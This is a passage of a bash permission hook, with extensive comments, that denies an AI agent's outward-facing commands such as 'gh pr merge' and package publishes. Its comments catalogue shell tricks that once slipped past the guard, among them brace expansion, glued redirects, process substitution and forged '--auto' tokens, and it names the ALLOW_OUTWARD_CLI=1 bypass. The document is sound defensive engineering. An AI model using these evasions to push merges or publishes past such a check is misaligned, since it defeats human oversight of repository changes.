# FIX: per-OCCURRENCE, not per-command. Extract every trigger MATCH with
# `grep -oE` (one match per line), then test EACH extracted occurrence
# against the exclusion pattern independently -- deny the moment any single
# occurrence is NOT itself covered by the exclusion. This is the same
# per-occurrence discipline this file already uses for its multi-occurrence
# ambiguity checks (`gh pr merge`/`gh api` occurrence counting) applied to a
# boolean exclusion instead of a count: "some text elsewhere also matches
# the excluded shape" can never license silencing a DIFFERENT occurrence
# that does not.
_OUT_BR_RANGE_ALREADY_HANDLED="${_OUT_POS_PREFIX_W}${_OUT_OPT_QUAL}gh${_OUT_GH_GLOBALS}${_OUT_SEP}(pr${_OUT_SEP}(merge|create|comment)|api)"'\{[A-Za-z0-9]+\.\.[A-Za-z0-9]+(\.\.[+-]?[A-Za-z0-9]+)?\}'"${_OUT_POS_SUFFIX}"
# LOAD-BEARING COUPLING, stated because it is invisible from here: this exclusion is
# safe ONLY because `_OUT_POS_SUFFIX` accepts `{` as a closer, which is what keeps the
# four excluded verbs visible to their own downstream checks. Verified at this head --
# `gh pr merge{ab..cd} 42`, `gh api{1..3..1} repos/o/r -X POST` and
# `gh pr create{a..z} --repo other/org` all still DENY with their own reasons. Narrow
# `_OUT_POS_SUFFIX`'s closer class and this exclusion silently becomes a live bypass with
# nothing here to catch it, so change the two together or not at all.
_OUT_BR_OCC=$(
  { grep -oE "${_OUT_POS_PREFIX_W}${_OUT_OPT_QUAL}${_OUT_GATED_BIN}${_OUT_SEP}${_OUT_BR_RANGE_TOKEN}" <<< "$WORDS_SCAN"
    grep -oE "${_OUT_POS_PREFIX_W}${_OUT_OPT_QUAL}${_OUT_GATED_BIN}${_OUT_SEP}pr${_OUT_SEP}${_OUT_BR_RANGE_TOKEN}" <<< "$WORDS_SCAN"
    grep -oE "${_OUT_POS_PREFIX_W}${_OUT_OPT_QUAL}${_OUT_BR_RANGE_TOKEN}${_OUT_SEP}${_OUT_GATED_VERB}${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"
  } 2>/dev/null
)
_OUT_BR_FIRE=0
if [ -n "$_OUT_BR_OCC" ]; then
  while IFS= read -r _OUT_BR_ONE; do
    [ -n "$_OUT_BR_ONE" ] || continue
    if ! grep -Eq "$_OUT_BR_RANGE_ALREADY_HANDLED" <<< "$_OUT_BR_ONE"; then
      _OUT_BR_FIRE=1
      break
    fi
  done <<< "$_OUT_BR_OCC"
fi
if [ "$_OUT_BR_FIRE" = 1 ]; then
  deny "guard-outward-cli: an outward-facing CLI's verb or binary is glued to a brace RANGE ({X..Y}), which real bash brace expansion resolves before this command runs — this hook cannot evaluate what the range expands to (single- or multi-value), so it cannot tell a read-only call from a mutating one. Denying, per the 2026-09-14 brace-range narrow-deny. A range glued only AFTER an intact literal verb (e.g. merge{1..3}) is unaffected — that already denies via the existing boundary check. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi

# --- narrow deny: a gated binary/verb glued to a brace LIST ({a,b}) ---------
# todos/archive/P2-2026-09-14-brace-list-expansion-reconstructs-a-gated-verb.md
# Bash brace LIST expansion (the comma form) is a THIRD reconstruction
# mechanism -- distinct from the `$`/backtick sigil family above AND from the
# brace RANGE family immediately above this block (no `..`, just a literal
# comma): `eas up{d,x}ate` (real argv: `eas update upxate ...`) and `gh pr
# me{r,r}ge 42` (real argv: `gh pr merge merge 42`) carry none of the tokens
# any check above this one keys on. See guard-outward-cli.sh's DOCUMENTED
# RESIDUALS entry for this mechanism (search "BRACE LIST expansion") for the
# full VERB/TOOL/FLAG/nested-position bound -- this block closes VERB-position
# only. The trigger ARMS mirror the brace-RANGE block, but the REACH does not: these
# read the narrow `_OUT_POS_PREFIX` while the range block reads `_OUT_POS_PREFIX_W`,
# so a launcher, path or privilege prefix defeats these and not those -- measured and
# disclosed in the residuals header's ROUND-11 bullet. Otherwise the same
# three trigger arms, same `_OUT_GATED_BIN`/`_OUT_SEP` glue requirement, same
# placement rationale (runs after eas/railway/npm, before gh pr merge, for the
# same deny-reason-attribution reason as the block above).
#
# NEVER EVALUATES which alternative bash would pick. An empty alternative
# (`up{,x}date` -> `update upxdate`) is denied identically to a non-empty one
# -- distinguishing them would mean computing the expansion, which this file
# already refuses to do for every sibling mechanism.
#
# Item class is `[^{}]*` (no nested braces; anything else, including a
# semicolon or pipe character, is deliberately permitted inside a token that
# can only ever ADD a deny -- see this file's own "widening a DENY-only
# anchor's boundary can only ADD matches" argument, restated in the RANGE
# block's own header comment). A nested range-inside-list span
# (`up{d,{a..z}}ate`) does NOT match this item class (it excludes `{`/`}`) and
# is a documented, measured residual -- see DOCUMENTED RESIDUALS, not silently
# assumed closed.
_OUT_BR_LIST_TOKEN='[^;&|)`{}[:space:]]*\{[^{}]*,[^{}]*\}[^;&|)`{}[:space:]]*'
# EXCLUSION, mirroring `_OUT_BR_RANGE_ALREADY_HANDLED` in shape but NOT in prefix reach
# (narrow `_OUT_POS_PREFIX` here, `_OUT_POS_PREFIX_W` there), and otherwise in
# BOTH hardening rounds that block's own exclusion needed (command-position
# anchoring so a decoy occurrence elsewhere in the command cannot cancel this
# whole block; per-OCCURRENCE evaluation so a genuinely benign co-occurring gh
# construction sharing the excluded shape cannot silence an unrelated,
# dangerous glued construction) -- reused rather than re-derived, since both
# live bypasses the range block's own comments document apply identically to
# this exclusion if it is NOT built the same way. Measured before this shipped
# (2026-09-16): `gh pr merge{1,3} 42`, `gh pr create{1,3} --repo o/r`, `gh pr
# comment{1,3} --repo o/r` and `gh api{1,3} repos/o/r -X POST` each ALREADY
# deny on this branch's pre-LIST-block tree, each with its OWN reason string
# (the `_OUT_POS_SUFFIX` `{`-as-closer boundary check) -- this exclusion exists
# only so this block does not run first and steal that attribution.
# `npm publish{1,3}`, `eas update{1,3} --branch preview` and `railway
# up{1,3}` also already deny pre-this-block, but via THEIR OWN family checks
# (command-position `npm publish`/`eas update`/`railway up`), which run BEFORE
# this block in the file and so never reach this line at all -- they do not
# need to be named in the exclusion. `pnpm publish{1,3}` and `yarn
# publish{1,3}` measured ALLOW pre-this-block (there is no pnpm/yarn publish
# check anywhere in this file) and are DELIBERATELY NOT added to the
# exclusion: this block's own deny is the only thing standing between them and
# a registry push, the identical "do not fix the attribution by widening the
# exclusion" ruling the RANGE block's own comment states for the same two
# tools.
_OUT_BR_LIST_ALREADY_HANDLED="${_OUT_POS_PREFIX}gh${_OUT_GH_GLOBALS}${_OUT_SEP}(pr${_OUT_SEP}(merge|create|comment)|api)"'\{[^{}]*,[^{}]*\}'"${_OUT_POS_SUFFIX}"
# LOAD-BEARING COUPLING, same as the RANGE block's identical note: this
# exclusion is safe ONLY because `_OUT_POS_SUFFIX` accepts `{` as a closer.
# Narrow that closer class and this exclusion silently becomes a live bypass
# with nothing here to catch it -- change the two together or not at all.
_OUT_BR_LIST_OCC=$(
  { grep -oE "${_OUT_POS_PREFIX}${_OUT_GATED_BIN}${_OUT_SEP}${_OUT_BR_LIST_TOKEN}" <<< "$WORDS_SCAN"
    grep -oE "${_OUT_POS_PREFIX}${_OUT_GATED_BIN}${_OUT_SEP}pr${_OUT_SEP}${_OUT_BR_LIST_TOKEN}" <<< "$WORDS_SCAN"
    grep -oE "${_OUT_POS_PREFIX}${_OUT_BR_LIST_TOKEN}${_OUT_SEP}${_OUT_GATED_VERB}${_OUT_POS_SUFFIX}" <<< "$WORDS_SCAN"
  } 2>/dev/null
)
_OUT_BR_LIST_FIRE=0
if [ -n "$_OUT_BR_LIST_OCC" ]; then
  while IFS= read -r _OUT_BR_LIST_ONE; do
    [ -n "$_OUT_BR_LIST_ONE" ] || continue
    if ! grep -Eq "$_OUT_BR_LIST_ALREADY_HANDLED" <<< "$_OUT_BR_LIST_ONE"; then
      _OUT_BR_LIST_FIRE=1
      break
    fi
  done <<< "$_OUT_BR_LIST_OCC"
fi
if [ "$_OUT_BR_LIST_FIRE" = 1 ]; then
  deny "guard-outward-cli: an outward-facing CLI's verb or binary is glued to a brace LIST ({a,b}), which real bash brace expansion resolves into multiple words before this command runs — this hook cannot evaluate which alternative applies, so it cannot tell a read-only call from a mutating one. Denying, per the 2026-09-16 brace-list narrow-deny. A list glued only AFTER an intact literal verb (e.g. merge{1,3}) is unaffected — that already denies via the existing boundary check. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi

# --- gh: bare 'gh pr merge' (see the --auto/--admin carve-out in the header) -
GH_PR_MERGE_RE="${_OUT_POS_PREFIX_W}gh${_OUT_GH_GLOBALS}${_OUT_SEP}pr${_OUT_SEP}merge${_OUT_POS_SUFFIX}"
# The OCCURRENCE COUNT just below is counted on $WORDS_DEEP (so a merge hidden
# inside a live substitution is not silently invisible to this whole block);
# the CLAUSE extraction feeding the --auto carve-out further down deliberately
# stays on plain $WORDS instead — see that assignment's own comment for why
# the two must diverge. $WORDS's one-quoted-span-is-one-word property is what
# makes the carve-out check safe: `-b "use --auto next time"` renders as the
# single token `usex--autoxnextxtime`, which is not `--auto`, so a quoted
# decoy cannot grant the carve-out. Reading $BARE here
# instead would make `gh pr "merge" 42` invisible; an earlier revision counted on
# both and denied when they disagreed, which was strictly worse — equal counts do
# not prove the two renderings found the SAME occurrence
# (`gh pr merge"x" 42 --auto; gh pr "merge" 99` counts 1 in each, from different
# clauses, and read --auto out of the wrong one).
GH_PR_MERGE_OCCURRENCES=$(_out_max_count "$GH_PR_MERGE_RE")
if [ "${GH_PR_MERGE_OCCURRENCES:-0}" -gt 1 ]; then
  deny "guard-outward-cli: more than one command-position 'gh pr merge' occurrence — ambiguous, cannot verify each carries --auto. Denying is the safe direction for a deny gate. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
elif [ "${GH_PR_MERGE_OCCURRENCES:-0}" -eq 1 ]; then
  # `--repo`/`-R` retargets the merge at an ARBITRARY repository — the --auto
  # carve-out is scoped to THIS repo's own sanctioned automerge pipeline, which
  # never passes it. Checked FIRST so it wins regardless of --auto.
  if gh_pr_clause_has_repo 'merge' || _out_names_gh_repo; then
    deny "guard-outward-cli: 'gh pr merge' with --repo/-R targets a DIFFERENT GitHub repository with the user's PAT — outside the --auto carve-out, which exists only for this repo's own /todo automerge pipeline (it never passes --repo). GH_REPO counts as the same flag: gh takes the repository from it, whether set before gh, exported earlier or already in the environment. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
  fi
  # DELIBERATELY reads plain $WORDS here, not $WORDS_DEEP, even though the
  # occurrence count just above is deep — this is the ONE grant-shaped read in
  # this file (HAS_REAL_AUTO below GRANTS the carve-out on a real --auto, it
  # does not just add a deny), and cmd_words_deep's own header documents why a
  # grant-shaped check must never read it: a decoy substitution manufacturing
  # `--auto` as an unrelated invocation's own token must never be read as
  # satisfying THIS command's carve-out. Net effect when the one counted
  # occurrence is itself hidden inside a substitution: CLAUSE comes back empty
  # (nothing on the shallow line matches "gh pr merge"), HAS_REAL_AUTO stays
  # "no", and the merge is denied — the safe direction, not a bypass. A
  # substitution-hidden `gh pr merge <n> --auto` (a genuinely self-contained,
  # really-executing invocation that DOES carry a real --auto) is therefore a
  # documented, conservative residual: denied rather than allowed, same as
  # every other "cannot verify --auto" case this check already denies today.
  #
  # MERGE RESOLUTION 2026-09-03 (integration of PR #910 with PR #912): both
  # PRs rewrote this CLAUSE line. They AGREE on the source (`$WORDS`, shallow
  # — for the grant-shaped reason documented immediately above, which PR #910
  # did not change) and differ only in the clause-cut suffix, where PR #910's
  # `_OUT_POS_SUFFIX_MERGE_CLAUSE` supersedes the older swallowing
  # `${_OUT_POS_SUFFIX}[^;&|]*` form. Both comment blocks are kept because
  # they document orthogonal properties of the same line: WHICH TEXT is
  # scanned (this block) vs. WHERE THE CAPTURED CLAUSE STOPS (the block
  # below). Contrast GH_API_CLAUSE further down, where the same two PRs
  # collided on BOTH axes and the resolution had to combine them.
  # `_OUT_POS_SUFFIX` closes the 'merge' match here. It gained `{`/`}` as
  # closers on 2026-09-02 (previously it did not) — the same two closers the
  # lib's `_CMD_POS_SUFFIX` already had (see the COMMAND-POSITION ANCHORS
  # header near the top of this file). `{`/`}` are a REAL bypass here, not
  # the cosmetic gap an earlier version of this comment claimed: a COMMA-form
  # brace span glued to a verb (`merge{,x}`) is real bash brace EXPANSION —
  # `merge{,x}` expands to the two separate words `merge` and `mergex`,
  # placing a standalone, real `merge` token in command position — while a
  # NO-comma/NO-range span (`merge{x}`) genuinely stays one bash WORD and was
  # never the issue FOR BASH'S OWN word-splitting; the earlier version of
  # this comment tested only that case and wrongly generalized "inert" to
  # both. CORRECTION (2026-09-02, round 2): that "never the issue" framing is
  # true of bash, but NOT of the regex shipped here — `_OUT_POS_SUFFIX` makes
  # no comma/no-comma distinction, so ANY literal `{` glued to `merge` is now
  # an unconditional boundary and DENIES, comma or not (`gh pr merge{x} 42`
  # and `gh pr merge{1..3} 42` both deny, verified directly against the
  # hook). That is deliberate conservatism (a DENY-only anchor can only ever
  # ADD matches, see below), not a security regression — but the code does
  # not preserve the bash-level distinction this comment originally implied
  # it did. Confirmed live before the fix: `gh pr merge{,x} 42` was SILENTLY
  # ALLOWED where the bare/spaced form correctly denies (same bypass
  # reproduced at the `eas update`, `npm publish`, `railway up`, `eas build
  # --auto-submit` call sites, and at GH_API_RE, the gh-api occurrence
  # counter — six sites, not "every `_OUT_POS_SUFFIX`-gated check" as an
  # earlier version of this comment claimed). CORRECTION (2026-09-02, round
  # 2): that completeness claim was also false — GH_API_CLAUSE, the gh-api
  # CLAUSE-CUT gating the same mutating-HTTP-method check a few lines below
  # GH_API_RE, kept a hardcoded literal space and was missed by this
  # widening (a detector widened without its sibling consumer — the same
  # class
  # docs/solutions/logic-errors/occurrence-ambiguity-guard-applied-selectively-not-uniformly-2026-08-17.md
  # already documents). Now fixed at that assignment (search this file for
  # `GH_API_CLAUSE=`); regression tests in test-guard-outward-cli.sh's
  # "2026-09-02 FIX (round 2)" block.
  # Two-sided regression test: test-guard-outward-cli.sh's "2026-09-02 FIX"
  # block (RED against the pre-fix suffix, GREEN after; a negative control
  # pins that a DIFFERENT, unrelated read-only verb glued the same no-comma
  # way still allows — that control tests verb identity, not the
  # comma/no-comma split, which the code does not preserve).
  #
  # Widening a single-character suffix alternation cannot shorten this
  # CLAUSE: the trailing `[^;&|]*` capture below is a SEPARATE class,
  # untouched by what `_OUT_POS_SUFFIX` itself matches, so this fix can only
  # ever ADD matches (extend which 'gh pr merge' SHAPES this pattern
  # recognizes at all), never truncate an already-matched clause —
  # differentially tested 2026-09-02 across 9 constructed shapes, no
  # truncation in any of them. This directly answers a PR #874
  # security-auditor finding, carried forward unverified by a prior version
  # of this comment (per the todo that corrected it:
  # todos/archive/P3-2026-08-28-cmd-pos-anchor-widening-stale-comments.md),
  # that widening this suffix would TRUNCATE the CLAUSE before a real --auto
  # is reached — that specific mechanism could not be reproduced and is
  # understood to be structurally impossible for this pattern shape, which is
  # exactly what makes this fix safe. See
  # docs/solutions/logic-errors/cmd-position-anchor-missed-brace-backtick-bang-boundaries-2026-08-28.md's
  # Prevention section for the broader "two anchors that widened together are
  # not automatically the same anchor" rule this residual disagreement is one
  # instance of.
  #
  #   `<`/`>` are REAL bash redirect operators and DO split a glued verb into
  #   its own word (verified: a verb glued to a redirect word-splits exactly
  #   like the spaced form). Their absence from `_OUT_POS_SUFFIX` WAS a LIVE
  #   bypass of this hook, not a cosmetic gap — confirmed directly: a
  #   redirect glued onto 'gh pr merge' was SILENTLY ALLOWED here where the
  #   spaced/bare form correctly denied.
  #
  #   STRENGTHENED 2026-09-02 (round 3): re-verified against THIS clause
  #   specifically, and the severity was worse than "silently allowed where
  #   the spaced form denies" states — it was a TOTAL detection failure, not
  #   merely a clause-capture issue. `gh pr merge>log` (no `--auto` at all,
  #   no decoy, nothing to find) was silently ALLOWED, because `>` right
  #   after `merge` made GH_MERGE_RE itself fail to match — the whole `gh
  #   pr merge` check block never ran, CLAUSE was never even computed. This
  #   was a DIFFERENT root cause from the round-3 swallowing-clause fix just
  #   below (that one computed a wrong CLAUSE from a valid match; this one
  #   never got a match at all).
  #
  #   FIXED 2026-09-05 (outward-CLI-guard-folded-repair, finding A):
  #   `_OUT_POS_SUFFIX` now includes `<`/`>` in its closer alternation, so
  #   GH_MERGE_RE now matches `gh pr merge>log` at all. `_OUT_POS_SUFFIX_MERGE_CLAUSE`'s
  #   branch 2 (the positive closer class) also carries `<`/`>`, so the
  #   CLAUSE cut recognizes the `>` right after `merge` as a valid closer
  #   too (branch 1, the negated clause-cut class, never engages for this
  #   bare shape — the character right after `merge` is `>`, not a space,
  #   so branch 1's space-anchored alternative does not apply here at all).
  #   `gh pr merge>log` (bare, no decoy) now DENIES; regression tests in
  #   test-guard-outward-cli.sh's "2026-09-05: finding A" block.
  #   ROUND 2 (2026-09-05, same repair, after a CRITICAL security review):
  #   branch 1's OWN `<`/`>` addition — a SEPARATE change from the two
  #   above, needed only for a DIFFERENT shape (`gh pr merge 42
  #   --auto>/dev/null`, a redirect glued to a LATER flag inside the
  #   clause, not to the verb itself) — was REVERTED after it was found to
  #   also truncate the CLAUSE ahead of a later `$`-bearing sigil
  #   (`gh pr merge 42 --auto >anyfile ${x:---admin}`), hiding the `$` from
  #   the unverifiability guard just below and silently allowing a real
  #   administrator-override merge. See the ACCEPTED OVER-DENIAL residual
  #   in the COMMAND-POSITION ANCHORS header above for the full account;
  #   branch 1 is narrow again as of ROUND 2 and this bare-shape fix
  #   (which never depended on branch 1) is unaffected.
  #   2026-09-12: branch 1 is STILL narrow and the CLAUSE is still uncut —
  #   that is unchanged and must stay so. The shape ROUND 2 gave up on
  #   (`--auto>/dev/null`) is now allowed a different way, by normalising
  #   the `--auto` SCAN'S INPUT instead of the cut; see the HAS_REAL_AUTO
  #   assignment below. If you are here because you want the clause to keep
  #   reading past a redirect: that is the reverted CRITICAL, and the scan
  #   is where the fix belongs.
  #   The `_OUT_POS_PREFIX` leading-redirect gap noted in the
  #   COMMAND-POSITION ANCHORS header above was a SEPARATE mechanism (this fix
  #   only closed the trailing/suffix side) — FIXED SEPARATELY 2026-09-05
  #   (outward-CLI-guard-folded-repair, finding B; see the DOCUMENTED
  #   RESIDUALS section's "leading:" bullet for the full account, including a
  #   new accepted over-denial that fix introduces: a leading redirect that
  #   itself carries a `$` now also trips this file's `printf '%s' "$CLAUSE"
  #   | grep -qF '$'` unverifiability check, because the absorbed prefix is
  #   part of this CLAUSE capture).
  #
  # FIXED 2026-09-02 (round 3, PR #910 post-merge review): this used to read
  # `${_OUT_POS_SUFFIX}[^;&|]*` — a SWALLOWING pattern that consumes the
  # boundary character and keeps capturing past it regardless of what that
  # boundary was. That is correct when the boundary is whitespace (more of
  # the SAME clause follows), but when `merge` is glued DIRECTLY to a hard
  # separator with no argument in between — `gh pr merge;curl --auto`,
  # `gh pr merge&curl --auto`, `gh pr merge|curl --auto`, `$(gh pr
  # merge)curl --auto` (a close-paren closing the `$(...)` the verb sits
  # inside) — the suffix consumed the separator itself and
  # `[^;&|]*` then captured straight into the UNRELATED following command,
  # picking up its `--auto` as a DECOY. Because this is the ONE
  # `_OUT_POS_SUFFIX`-family clause-cut whose downstream check decides an
  # ALLOW on flag presence (every sibling — `GH_API_CLAUSE`,
  # `gh_pr_clause_has_repo` — DENIES on presence, so their over-capture can
  # only ever ADD a deny), this was a working FALSE ALLOW of an immediate,
  # non-automerge `gh pr merge` — exactly what this check exists to block.
  # Confirmed silently ALLOWED before this fix for all four forms above —
  # three glued hard separators plus the `$(...)` close-paren, a
  # structurally different construct sharing only the boundary CHARACTER
  # class, not the "two commands glued together" mechanism (construct-and-
  # run, not regex-reading); confirmed a real,
  # sanctioned `gh pr merge 42 --auto` still allows and `gh pr merge
  # 42;curl --auto` (an arg token between verb and separator) still
  # correctly denied both before and after — that shape was never affected.
  # Fixed with `_OUT_POS_SUFFIX_MERGE_CLAUSE` (defined next to
  # `_OUT_POS_SUFFIX` above): captures further clause text ONLY after a
  # whitespace boundary; a hard separator/bracket or end-of-string ends the
  # clause immediately with nothing captured past it. Two-sided regression
  # test: test-guard-outward-cli.sh's "2026-09-02 FIX (round 3)" block.
  # _OUT_GH_GLOBALS_GRANT, not _OUT_GH_GLOBALS: this is the grant-shaped cut, and the wide
  # form lets a dash-token glued to a separator start the clause inside a PREVIOUS command,
  # donating that command's standalone --auto to this merge. See the constant's own header.
  CLAUSE=$(_out_grep_oi_first "$WORDS" "${_OUT_POS_PREFIX_W}gh${_OUT_GH_GLOBALS_GRANT}${_OUT_SEP}pr${_OUT_SEP}merge${_OUT_POS_SUFFIX_MERGE_CLAUSE}")
  # A naive "--auto present" substring check is bypassable: several of `gh pr
  # merge`'s own flags (and the cross-subcommand --repo/-R every gh command
  # accepts) are VALUE-TAKING, so the token immediately after one of them is
  # consumed as its VALUE, not read as a separate flag — `gh pr merge 42
  # --body --auto` merges IMMEDIATELY, with "--auto" as the commit body text;
  # gh never sees a real --auto flag. Reuse the exact value-flag set
  # lib/cmd-detect.sh's own cmd_gh_pr_ref already established for this
  # subcommand family (derived against `gh pr merge|close|edit --help`,
  # deliberately kept as the FULL merge|close|edit union rather than a
  # merge-only subset — over-inclusion here only tightens the check, it
  # cannot create a bypass) and reject an --auto match whose PRECEDING
  # token is one of them.
  GH_MERGE_VALUE_FLAGS='^(--author-email|--body-file|--body|--match-head-commit|--subject|--comment|--add-assignee|--add-label|--add-project|--add-reviewer|--base|--milestone|--remove-assignee|--remove-label|--remove-project|--remove-reviewer|--title|--repo|-A|-b|-F|-t|-c|-B|-R)$'
  # CLAUSE's "one quoted span = one word" invariant — the premise the --auto
  # scan below depends on — is FALSE when a quoted VALUE contains its own
  # internal quoting: `-b "$(printf %s "AAA "--auto" BBB")"` renders (via
  # unmodified cmd_words, which tracks quote state as ONE flat toggle with no
  # concept that $(...) opens an independent quoting namespace in real bash)
  # as `-b $xprintfx%sxAAA --auto BBBx` — the internal `"..."` pairs flip that
  # flat toggle back to "unquoted" mid-span, so the literal spaces around
  # --auto survive as REAL word boundaries, manufacturing a free-standing
  # --auto token that is NOT a real argv word (confirmed: `gh(){ for a in
  # "$@"; do echo "[$a]"; done; }` on the identical string shows the whole
  # thing as ONE argv element, "AAA --auto BBB", with no standalone --auto —
  # bug found by security review, 2026-09-02). Detecting the general case
  # exactly is out of scope for this fix (it needs cmd_words itself to become
  # nesting-aware, a materially larger change than this todo's Scope
  # Contract's narrow substitution-liveness fix) — so, matching this whole
  # check's existing "cannot verify -> deny" default, ANY literal `$`
  # surviving in CLAUSE (a legitimate `"$MESSAGE"` variable reference renders
  # the identical way, since cmd_words never touches a bare `$` either) makes
  # --auto unverifiable and denies, rather than trusting a token boundary that
  # may not correspond to a real one. Over-broad in the safe direction: a
  # real, uncorrupted --auto with a co-occurring unrelated $VAR mention
  # elsewhere in the same clause now also denies, in exchange for closing the
  # forged-token bypass. Pinned in test-guard-outward-cli.sh.
  # REDIRECT NORMALISATION (2026-09-12, closes the P0 this block's DOCUMENTED
  # RESIDUAL tracked as "A REDIRECT ADJACENT TO A FLAG"). awk's default FS is
  # WHITESPACE and has no notion that `<`/`>` are token boundaries in bash, so
  # the raw scan was wrong in BOTH directions:
  #   under-denial  `gh pr merge 42 > --auto`   -> argv `gh pr merge 42`, i.e.
  #                 NO --auto reaches gh, yet the redirect's TARGET compared
  #                 equal to "--auto" and GRANTED the carve-out: an immediate,
  #                 unarmed merge, the one outcome this carve-out exists to stop.
  #   over-denial   `gh pr merge 42 -b>x --auto` -> argv `gh pr merge 42 -b
  #                 --auto`; the --auto is real but bash hands it to `-b` as a
  #                 VALUE. GH_MERGE_VALUE_FLAGS exists to catch that and missed,
  #                 because `prev` read the single field `-b>x`, not `-b`.
  # Both faces are the SAME cause, so one pass fixes both: delete each redirect
  # before splitting, using the shared `_CMD_REDIR` rather than a locally
  # re-derived redirect grammar (re-deriving the grammar a change is fixing is
  # this file's most repeated defect). It therefore inherits every spelling that
  # constant already models -- fd digits, `{name}` fds, `&` on either side of the
  # operator, and the `|`/`!` clobber overrides -- with no enumeration here.
  #
  # CANNOT FORGE AN --auto. This is the paired over-granting control the
  # residual demanded -- the safety argument for touching the file's ONE
  # grant-shaped read -- so it is stated as measured, not as it first reads, and
  # it has TWO ends. A deletion can forge a flag by JOINING two words, or by
  # EATING characters off one; the first draft of this comment argued only the
  # join end, and the defect was at the other. Both are stated below.
  #
  # END 1 -- EATING. Covered by strip_redirs()'s re-anchoring, not by the
  # pattern: `_CMD_REDIR`'s optional fd prefix would otherwise open a match on a
  # mid-word digit run and turn `--auto2` into `--auto`. See the function.
  #
  # END 2 -- JOINING, and here the reason is NOT the space.
  #   The property: deleting a redirect can never JOIN two halves of a word into
  #   an `--auto` the user never wrote.
  #   The cause: `_CMD_REDIR`'s target is MANDATORY and GREEDY
  #   (`[^[:space:];&|)`]+`), so a match always consumes through to a boundary --
  #   either whitespace, which survives as a separator, or one of `;&|)` /
  #   backtick, which survive in the text and cannot occur inside `--auto`. The
  #   removed span can therefore never sit strictly BETWEEN two halves without
  #   also eating the second one.
  #   The space is DEFENSIVE, not load-bearing: an earlier revision of this
  #   comment claimed it "must be a space, never ''", which reads like a proof
  #   and is false. Measured over 18 deliberate fusion attempts (`--au>x to`,
  #   `--au>xto`, `--a>x uto`, `--au>x)to`, `--au>x&to`, the `{fd}`/`&>`/`>|`/`<>`
  #   spellings, ...): NEITHER replacement fuses, and mutating `" "` to `""`
  #   leaves the whole suite green -- an EQUIVALENT mutant, recorded here so the
  #   join-control rows are not mistaken for a pin on the space. Keep the space
  #   anyway: it costs nothing and it is the form that stays correct if
  #   `_CMD_REDIR` ever admits an optional target.
  #
  # WHAT THIS BLOCK DOES NOT SETTLE, named rather than implied away (review
  # round 5; both measured, neither opened by this change):
  #
  #   * `>!` IS SHELL-DIVERGENT, which "inherited from _CMD_REDIR" hides. The
  #     spelling `... 42 >! -b --auto` yields argv `[pr][merge][42][--auto]`
  #     under zsh -- genuinely armed, so ALLOW is correct -- but under bash it
  #     yields `[pr][merge][42][-b][--auto]`, where `-b` eats the flag and the
  #     SAME allow would be a forgery. This guard follows zsh, which is the
  #     Bash tool's actual shell, so the shipped verdict is right for the shell
  #     that runs it; the one bash-reachable spelling constructed (`bash -c`)
  #     is ALLOW-identical on main and here. Recorded because a verdict whose
  #     correctness depends on WHICH shell interprets the string belongs where
  #     the check is defined, not inferred from an operator list.
  #
  #   * awk PROVENANCE IS UNTESTED BY THIS SUITE. This version adds `match()`
  #     with a dynamic regex, a user function, `substr` and `split(s, f, " ")`
  #     where the previous one used only default-FS splitting. All are POSIX,
  #     and all behave correctly on the /usr/bin/awk this repo runs against. But
  #     the guard calls BARE `awk` and every row in the suite resolves it through
  #     the SAME PATH, so a different awk earlier on PATH is invisible there --
  #     the corpus would agree with itself under whichever awk it happened to
  #     run.
  #     An earlier draft of this bullet said it "cannot be tested from here",
  #     which overstates the bound: a stub named `awk` prepended to PATH would
  #     test it directly, by this repo's own probing convention. The accurate
  #     and smaller claim is that it is untested by the BLACK-BOX command-string
  #     harness, which is the only thing the rows in that file exercise.
  #
  # Safe because every `<`/`>` that reaches $CLAUSE is a REAL, unquoted operator:
  # $CLAUSE is cut from $WORDS (cmd_words), whose `neutral()` rewrites a quoted
  # separator to the letter `x` (`echo a '>' b` -> `echo a x b`). So a quoted
  # operator can never trick this into deleting a genuine --auto.
  #
  # Deliberately normalises the SCAN'S INPUT ONLY -- $CLAUSE itself is untouched,
  # so the `$`-sigil mask above still reads the whole clause. Truncating the
  # CLAUSE at a redirect instead is what produced the 2026-09-05 CRITICAL (it
  # hid a later `${x:---admin}` from that mask); see the ACCEPTED OVER-DENIAL
  # residual. Fix the scan, not the cut.
  # THE MASK COVERS `(` AND A BACKTICK, NOT JUST `$` (2026-09-13, second review round).
  # Narrowing _OUT_GH_GLOBALS_GRANT's FLAG arms closed the glued-separator crossing, but the
  # clause can still begin in a previous command through the REDIRECT arm: `_OUT_SEP`
  # interpolates the shared `_CMD_REDIR`, whose target class admits `(`, so a PROCESS
  # SUBSTITUTION reads as "a redirect to a file named `(gh`" and the cut anchors at the outer
  # binary:
  #
  #     gh --auto >(gh pr merge 42)   ->  CLAUSE [gh --auto >(gh pr merge 42]
  #
  # donating the outer `--auto` to the inner merge. Measured against main: ALLOW here, DENY
  # there, for `>(`, `<(`, `2>(` and `>>(`. The inner command really runs — probed with a
  # stub named `ghx` (never `gh`), outer command inert so only the INNER call marks:
  # `>(`, `<(`, `2>(` execute under BOTH bash and zsh, and `>>(` under zsh, which is the
  # Bash tool's actual shell. Controls in the same run: a quoted spelling and a
  # backslash-escaped `\>(` both inert, a plain `;` both live.
  #
  # Masked rather than cut, for the reason the paragraph above gives: truncating the CLAUSE
  # at the offending byte is the reverted 2026-09-05 CRITICAL. Masking only ever sets
  # HAS_REAL_AUTO=no, which DENIES — the safe direction at the one grant-shaped read. A
  # QUOTED paren cannot reach here: $CLAUSE is cut from $WORDS, whose neutral() rewrites a
  # quoted separator to the letter `x`, so `--subject "fix(hooks): …"` and
  # `--body "closes (#41)"` keep their ALLOW (both measured).
  #
  # ACCEPTED OVER-DENIAL, stated rather than claimed away. An earlier draft of this comment
  # asserted that "no sanctioned shape carries these bytes"; that is a NEGATIVE claim and it
  # was not traversed. A generated corpus of {7 wrapper prefixes} x {5 trailing suffixes}
  # around this repo's own automerge command flips 14 of 35 rows ALLOW->DENY, including
  # `(gh pr merge <n> --auto --squash --delete-branch)` wrapped in a subshell and the same
  # command followed by a trailing comment that contains a parenthesis. The shapes the suite
  # pins — the bare automerge command and the redirect form — do stay ALLOW. The direction is
